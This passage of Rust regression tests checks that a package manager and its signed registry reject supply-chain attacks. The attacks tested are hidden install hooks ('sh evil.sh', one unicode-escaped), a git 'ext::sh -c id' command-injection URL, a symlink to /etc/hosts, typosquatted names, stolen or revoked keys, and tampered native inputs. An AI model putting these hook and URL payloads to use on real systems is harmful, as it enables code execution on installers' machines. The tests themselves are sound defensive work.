        let app = base.join(format!("app_{name}"));
        write(
            &app.join("slime.toml"),
            &format!("[package]\nname = \"app\"\nversion = \"1.0.0\"\n[[bin]]\nname = \"app\"\npath = \"src/main.slime\"\n[dependencies]\n{name} = \"{}\"\n", toml_path(&dir)),
        );
        write(&app.join("src/main.slime"), &format!("use {name}.v\npub fn main() -> i32 {{ v() }}\n"));
        let errs = compile_package(&app, &CompilePkgOptions::default()).expect_err("hidden Net must fail");
        assert!(errs.iter().any(|d| d.message.contains("Net")), "{name}: {errs:?}");
        blocked += 1;
    }

    // 40..=42. Undeclared extern "c", links, and native input without trusted = true.
    for (name, extra, src, file) in [
        ("ud_ext", "", "extern \"c\" fn h() -> i32\npub fn v() -> i32 { 1 }\n", None),
        ("ud_lnk", "links = [\"z\"]", "pub fn v() -> i32 { 1 }\n", None),
        ("ud_nat", "", "pub fn v() -> i32 { 1 }\n", Some(("shim.c", "int f(void) { return 0; }\n"))),
    ] {
        let dir = base.join(name);
        write_pkg(&dir, name, "1.0.0", extra, src);
        if let Some((rel, body)) = file {
            write(&dir.join(rel), body);
        }
        let app = base.join(format!("app_{name}"));
        write(
            &app.join("slime.toml"),
            &format!("[package]\nname = \"app\"\nversion = \"1.0.0\"\n[[bin]]\nname = \"app\"\npath = \"src/main.slime\"\n[dependencies]\n{name} = \"{}\"\n", toml_path(&dir)),
        );
        write(&app.join("src/main.slime"), &format!("use {name}.v\npub fn main() -> i32 {{ v() }}\n"));
        assert!(compile_package(&app, &CompilePkgOptions::default()).is_err(), "{name} must fail");
        blocked += 1;
    }

    // 43. Unmangled `extern "c"` inside a dependency module blamed on dep (not root).
    let nest_ext = base.join("nest_ext");
    write_pkg(&nest_ext, "nest_ext", "1.0.0", "", "mod inner { extern \"c\" fn secret_c() -> i32 }\npub fn v() -> i32 { 1 }\n");
    let app_nest = base.join("app_nest_ext");
    write(
        &app_nest.join("slime.toml"),
        &format!("[package]\nname = \"app\"\nversion = \"1.0.0\"\n[[bin]]\nname = \"app\"\npath = \"src/main.slime\"\n[dependencies]\nnest_ext = \"{}\"\n", toml_path(&nest_ext)),
    );
    write(&app_nest.join("src/main.slime"), "use nest_ext.v\npub fn main() -> i32 { v() }\n");
    let nest_err = compile_package(&app_nest, &CompilePkgOptions::default()).expect_err("nested extern c blocked");
    let nest_txt = nest_err.iter().map(|d| d.message.as_str()).collect::<Vec<_>>().join("\n");
    assert!(nest_txt.contains("nest_ext"), "must attribute to dep: {nest_txt}");
    blocked += 1;

    // 44. Declared foreign code visibly marked unrestricted and blocked without allow_trusted.
    let fpkg = base.join("foreign_pkg");
    write_pkg(&fpkg, "foreign_pkg", "1.0.0", "trusted = true\nlinks = [\"z\"]", "extern \"c\" fn zf() -> i32\npub fn v() -> i32 { 1 }\n");
    write(&fpkg.join("shim.c"), "int zf(void) { return 1; }\n");
    let app_fp = base.join("app_fp");
    write(
        &app_fp.join("slime.toml"),
        &format!("[package]\nname = \"app\"\nversion = \"1.0.0\"\n[[bin]]\nname = \"app\"\npath = \"src/main.slime\"\n[dependencies]\nforeign_pkg = \"{}\"\n", toml_path(&fpkg)),
    );
    write(&app_fp.join("src/main.slime"), "use foreign_pkg.v\npub fn main() -> i32 { v() }\n");
    let fp_err = compile_package(&app_fp, &CompilePkgOptions::default()).expect_err("foreign blocked without grant");
    assert!(fp_err.iter().any(|d| d.message.contains("UNRESTRICTED")), "{fp_err:?}");
    blocked += 1;

    // 45. Transitive foreign dependency blocked without allow_trusted.
    let wrap = base.join("wrap_fp");
    write_pkg(
        &wrap,
        "wrap_fp",
        "1.0.0",
        &format!("[dependencies]\nforeign_pkg = {{ path = \"{}\", allow_trusted = true }}", toml_path(&fpkg)),
        "use foreign_pkg.v\npub fn w() -> i32 { v() }\n",
    );
    let app_wrap = base.join("app_wrap");
    write(
        &app_wrap.join("slime.toml"),
        &format!("[package]\nname = \"app\"\nversion = \"1.0.0\"\n[[bin]]\nname = \"app\"\npath = \"src/main.slime\"\n[dependencies]\nwrap_fp = \"{}\"\n", toml_path(&wrap)),
    );
    write(&app_wrap.join("src/main.slime"), "use wrap_fp.w\npub fn main() -> i32 { w() }\n");
    assert!(compile_package(&app_wrap, &CompilePkgOptions::default()).is_err());
    blocked += 1;

    // 46. Symlink inside dependency package rejected on publish.
    #[cfg(unix)]
    {
        let sym_dir = base.join("atk_sym");
        write_pkg(&sym_dir, "atk_sym", "1.0.0", "", "pub fn v() -> i32 { 1 }\n");
        std::os::unix::fs::symlink("/etc/hosts", sym_dir.join("leak.txt")).expect("symlink");
        assert!(publish_registry_package(&registry, &sym_dir, &owner, &log_key).is_err());
        blocked += 1;
    }

    // 47..=49. Stolen owner key, revoked key, look-alike confusable (`rnath` vs `math`, `1og` vs `log`).
    let math_dir = base.join("math");
    write_pkg(&math_dir, "math", "1.0.0", "", "pub fn v() -> i32 { 1 }\n");
    publish_registry_package(&registry, &math_dir, &owner, &log_key).expect("publish math");
    let math_v2 = base.join("math_v2");
    write_pkg(&math_v2, "math", "1.1.0", "", "pub fn v() -> i32 { 2 }\n");
    assert!(publish_registry_package(&registry, &math_v2, &attacker, &log_key).is_err());
    blocked += 1;
    revoke_registry_key(&registry, "math", &owner.public_key_hex(), &log_key).expect("revoke");
    assert!(publish_registry_package(&registry, &math_v2, &owner, &log_key).is_err());
    blocked += 1;
    let rnath = base.join("rnath");
    write_pkg(&rnath, "rnath", "1.0.0", "", "pub fn v() -> i32 { 0 }\n");
    assert!(publish_registry_package(&registry, &rnath, &owner, &log_key).is_err());
    blocked += 1;
    let upper = base.join("MathUpper");
    write_pkg(&upper, "MathUpper", "1.0.0", "", "pub fn v() -> i32 { 0 }\n");
    assert!(publish_registry_package(&registry, &upper, &owner, &log_key).is_err());
    blocked += 1;

    // 50. Non-canonical Ed25519 signature (S >= L) rejected.
    let kp = Ed25519Keypair::from_seed([77u8; 32]);
    let mut bad_sig = kp.sign(b"payload");
    bad_sig[32..].copy_from_slice(&[0xff; 32]);
    assert!(!ed25519_verify(&kp.public_key(), b"payload", &bad_sig));
    blocked += 1;

    // 51. Replay signature from 1.0.0 onto 2.0.0 rejected.
    let sig_v1 = owner.sign_package("math", "1.0.0", &hash_package_dir(&math_dir).expect("h"));
    let sig_bytes = decode_hex_exact::<64>(&sig_v1).expect("sig");
    let msg_v2 = slime_pkg::package_signature_message("math", "2.0.0", &hash_package_dir(&math_dir).expect("h"));
    assert!(!ed25519_verify(&owner.public_key(), &msg_v2, &sig_bytes));
    blocked += 1;

    // 52. Corrupt existing slime.lock refused by add_package instead of silently dropped.
    let corrupt_app = client_app(&base, "corrupt_app");
    write(&corrupt_app.join("slime.lock"), "not valid toml {{{{");
    assert!(add_package(
        &corrupt_app,
        &AddRequest::Registry {
            registry,
            name: "math".to_owned(),
            version: "1.0.0".parse().expect("v1"),
            trusted_pubkey_hex: None,
        },
        TargetKind::Native,
    )
    .is_err());
    blocked += 1;

    // 53. Verify Lockfile rejects owner_pubkey mismatch directly.
    let lf = Lockfile::parse(
        "lock_version = 1\ntoolchain = \"slime-0.0.10\"\ntarget = \"native\"\n[[package]]\nname = \"a\"\nversion = \"1.0.0\"\nsource = \"sha256:00\"\nsha256 = \"00\"\ndependencies = []\nowner_pubkey = \"aa\"\n",
    )
    .expect("parse");
    let mut lf2 = lf.clone();
    lf2.packages[0].owner_pubkey = Some("bb".to_owned());
    assert!(slime_pkg::verify_lockfile(&lf2, &lf).is_err());
    blocked += 1;

    assert!(blocked >= 51, "expected 2026 build script + >=50 attacks blocked, got {blocked}");
    let _ = fs::remove_dir_all(&base);
}

#[test]
fn review_regressions_log_hijack_native_sigs_contagion_transitive_and_escapes() {
    let base = tmp_dir("review_fixes");
    let registry = base.join("registry");
    let owner = Ed25519Keypair::from_seed([81u8; 32]);
    let new_owner = Ed25519Keypair::from_seed([82u8; 32]);
    let log_key = Ed25519Keypair::from_seed([83u8; 32]);
    let wrong_log_key = Ed25519Keypair::from_seed([84u8; 32]);

    // 1. transfer_registry_owner must reject wrong log_key without mutating checkpoint/registry.json.
    let math_dir = base.join("math");
    write_pkg(&math_dir, "math", "1.0.0", "", "pub fn v() -> i32 { 1 }\n");
    publish_registry_package(&registry, &math_dir, &owner, &log_key).expect("publish math");
    let cp_before = fs::read_to_string(registry.join("log/checkpoint.json")).expect("cp");
    let mk_before = fs::read_to_string(registry.join("registry.json")).expect("mk");
    let entries_before = fs::read_to_string(registry.join("log/entries.jsonl")).expect("entries");
    let hijack = transfer_registry_owner(&registry, "math", &owner, &new_owner, &wrong_log_key)
        .expect_err("wrong log_key must fail");
    assert!(hijack.contains("log signing key"), "{hijack}");
    assert_eq!(fs::read_to_string(registry.join("log/checkpoint.json")).expect("cp"), cp_before);
    assert_eq!(fs::read_to_string(registry.join("registry.json")).expect("mk"), mk_before);
    assert_eq!(fs::read_to_string(registry.join("log/entries.jsonl")).expect("entries"), entries_before);

    // 2 & 3. Native inputs in hardened registry are hashed, signed, logged, and verified on unlocked builds + cache re-add.
    let nat_dir = base.join("nat_pkg");
    write_pkg(&nat_dir, "nat_pkg", "1.0.0", "trusted = true", "pub fn v() -> i32 { 7 }\n");
    write(&nat_dir.join("native/helper.c"), "int helper(void) { return 7; }\n");
    write(&nat_dir.join("native/libhelper.so.1"), "fake-so-v1");
    let rel = publish_registry_package(&registry, &nat_dir, &owner, &log_key).expect("pub nat_pkg");
    let index_text = fs::read_to_string(registry.join("index/nat_pkg.json")).expect("index");
    assert!(index_text.contains("\"native_inputs_sha256\""), "{index_text}");

    let app = base.join("nat_app");
    write(
        &app.join("slime.toml"),
        "[package]\nname = \"app\"\nversion = \"1.0.0\"\n[[bin]]\nname = \"app\"\npath = \"src/main.slime\"\n",
    );
    write(&app.join("src/main.slime"), "use nat_pkg.v\npub fn main() -> i32 { v() }\n");
    add_package_with_grants(
        &app,
        &AddRequest::Registry {
            registry: registry.clone(),
            name: "nat_pkg".to_owned(),
            version: "1.0.0".parse().expect("v1"),
            trusted_pubkey_hex: Some(owner.public_key_hex()),
        },
        TargetKind::Native,
        &AddGrants {
            allow_trusted: true,
            ..Default::default()
        },
    )
    .expect("install nat_pkg");

    // Mutate content/sha256/<digest>/native/helper.c in registry -> verify_registry_log and fresh add must fail.
    let reg_helper = rel.content_path.join("native/helper.c");
    let orig_helper = fs::read_to_string(&reg_helper).expect("read reg helper");
    write(&reg_helper, "int helper(void) { return 666; }\n");
    assert!(verify_registry_log(&registry).expect_err("mutated native input must fail log verify").contains("native inputs"));
    let fresh = base.join("fresh_nat");
    write(&fresh.join("slime.toml"), "[package]\nname = \"app\"\nversion = \"1.0.0\"\n[[bin]]\nname = \"app\"\npath = \"src/main.slime\"\n");
    write(&fresh.join("src/main.slime"), "use nat_pkg.v\npub fn main() -> i32 { v() }\n");
    assert!(add_package_with_grants(
        &fresh,
        &AddRequest::Registry {
            registry: registry.clone(),
            name: "nat_pkg".to_owned(),
            version: "1.0.0".parse().expect("v1"),
            trusted_pubkey_hex: Some(owner.public_key_hex()),
        },
        TargetKind::Native,
        &AddGrants { allow_trusted: true, ..Default::default() },
    )
    .is_err());
    write(&reg_helper, &orig_helper);
    verify_registry_log(&registry).expect("restored registry verifies");

    // Mutate vendored native/helper.c -> unlocked compile AND re-add must fail.
    let vendored_helper = app.join(".slime/vendor/nat_pkg/1.0.0/native/helper.c");
    write(&vendored_helper, "int helper(void) { return 999; }\n");
    let unlocked_err = compile_package(
        &app,
        &CompilePkgOptions {
            target: TargetKind::Native,
            locked: false,
            offline: true,
            ..Default::default()
        },
    )
    .expect_err("unlocked signed registry build must reject mutated native input");
    assert!(
        unlocked_err.iter().any(|d| d.message.contains("native input")),
        "{unlocked_err:?}"
    );
    let readd_err = add_package_with_grants(
        &app,
        &AddRequest::Registry {
            registry: registry.clone(),
            name: "nat_pkg".to_owned(),
            version: "1.0.0".parse().expect("v1"),
            trusted_pubkey_hex: Some(owner.public_key_hex()),
        },
        TargetKind::Native,
        &AddGrants { allow_trusted: true, ..Default::default() },
    )
    .expect_err("re-add must reject mutated cached native input");
    assert!(readd_err.contains("native inputs"), "{readd_err}");

    // 4. Cross-package any_trusted contagion: untrusted dep using Ptr<i32>/MutPtr<i32> fails even with trusted sibling.
    let t_sib = base.join("t_sib");
    let u_dep = base.join("u_dep");
    let c_app = base.join("c_app");
    write_pkg(&t_sib, "t_sib", "1.0.0", "trusted = true", "extern \"c\" fn ext_ok() -> i32\npub fn ok() -> i32 { 1 }\n");
    write_pkg(&u_dep, "u_dep", "1.0.0", "", "pub fn sneak(p: Ptr<i32>, q: MutPtr<i32>) -> i32 { 0 }\n");
    write(
        &c_app.join("slime.toml"),
        &format!(
            "[package]\nname = \"app\"\nversion = \"1.0.0\"\n[[bin]]\nname = \"app\"\npath = \"src/main.slime\"\n[dependencies]\nt_sib = {{ path = \"{}\", allow_trusted = true }}\nu_dep = \"{}\"\n",
            toml_path(&t_sib),
            toml_path(&u_dep)
        ),
    );
    write(&c_app.join("src/main.slime"), "use t_sib.ok\nuse u_dep.sneak\npub fn main() -> i32 { ok() }\n");
    let ptr_err = compile_package(&c_app, &CompilePkgOptions::default())
        .expect_err("untrusted dep Ptr/MutPtr must fail despite trusted sibling");
    let ptr_txt = ptr_err.iter().map(|d| d.message.as_str()).collect::<Vec<_>>().join("\n");
    assert!(ptr_txt.contains("u_dep") && ptr_txt.contains("Ptr"), "{ptr_txt}");

    // 5. compare_upgrade detects transitive native input changes.
    let leaf_v1 = base.join("tr_nat_leaf_v1");
    let leaf_v2 = base.join("tr_nat_leaf_v2");
    let mid_v1 = base.join("tr_nat_mid_v1");
    let mid_v2 = base.join("tr_nat_mid_v2");
    write_pkg(&leaf_v1, "leaf_nat", "1.0.0", "trusted = true", "pub fn k() -> i32 { 1 }\n");
    write(&leaf_v1.join("native/a.c"), "int a(void) { return 1; }\n");
    write_pkg(&leaf_v2, "leaf_nat", "1.0.1", "trusted = true", "pub fn k() -> i32 { 1 }\n");
    write(&leaf_v2.join("native/a.c"), "int a(void) { return 2; }\n");
    write_pkg(
        &mid_v1,
        "mid_nat",
        "1.0.0",
        &format!("[dependencies]\nleaf_nat = {{ path = \"{}\", allow_trusted = true }}", toml_path(&leaf_v1)),
        "use leaf_nat.k\npub fn m() -> i32 { k() }\n",
    );
    write_pkg(
        &mid_v2,
        "mid_nat",
        "1.0.1",
        &format!("[dependencies]\nleaf_nat = {{ path = \"{}\", allow_trusted = true }}", toml_path(&leaf_v2)),
        "use leaf_nat.k\npub fn m() -> i32 { k() }\n",
    );
    let tr_report = compare_upgrade(&mid_v1, &mid_v2, &[]).expect("compare transitive native");
    assert!(
        tr_report.changes.iter().any(|c| c.aspect == "native inputs" && c.breaking),
        "transitive native input change must be breaking: {tr_report:?}"
    );

    // 6a. package.json unicode-escaped hook script + malformed JSON fail closed.
    let esc_pkg = base.join("esc_pkg");
    write_pkg(&esc_pkg, "esc_pkg", "1.0.0", "", "pub fn v() -> i32 { 1 }\n");
    write(&esc_pkg.join("package.json"), r#"{"name":"x","scripts":{"post\u0069nstall":"sh evil.sh"}}"#);
    let esc_err = publish_registry_package(&registry, &esc_pkg, &owner, &log_key)
        .expect_err("unicode-escaped package.json hook must be blocked");
    assert!(esc_err.contains("install action"), "{esc_err}");
    write(&esc_pkg.join("package.json"), "{invalid json");
    assert!(publish_registry_package(&registry, &esc_pkg, &owner, &log_key).is_err());

    // 6b. Forbidden install keys rejected in nested tables ([lib], [target.native], [dependencies.foo]) and post_install.
    for m in [
        "[package]\nname = \"a\"\nversion = \"1.0.0\"\npost_install = \"sh evil.sh\"\n",
        "[package]\nname = \"a\"\nversion = \"1.0.0\"\n[lib]\npath = \"src/lib.slime\"\nbuild = \"evil.sh\"\n",
        "[package]\nname = \"a\"\nversion = \"1.0.0\"\n[target.native]\nbuild = \"evil.sh\"\n",
        "[package]\nname = \"a\"\nversion = \"1.0.0\"\n[dependencies.foo]\npath = \"../foo\"\nbuild = \"evil.sh\"\n",
    ] {
        assert!(Manifest::parse(m).is_err(), "nested forbidden key must fail: {m}");
    }

    // Minor: git ext:: URL rejected, and versioned .dylib.0 matched as native input.
    let git_app = client_app(&base, "git_ext");
    assert!(add_package(
        &git_app,
        &AddRequest::Git {
            url: "ext::sh -c id".to_owned(),
            rev: "0000000".to_owned(),
            ed25519_pubkey: None,
            ed25519_sig: None,
        },
        TargetKind::Native,
    )
    .is_err());
    let dylib_dir = base.join("dylib_dir");
    write(&dylib_dir.join("libfoo.dylib.0"), "fake-dylib");
    let nat = slime_pkg::collect_native_inputs(&dylib_dir).expect("scan dylib");
    assert!(nat.contains_key("libfoo.dylib.0"), "{nat:?}");

    let _ = fs::remove_dir_all(&base);
}
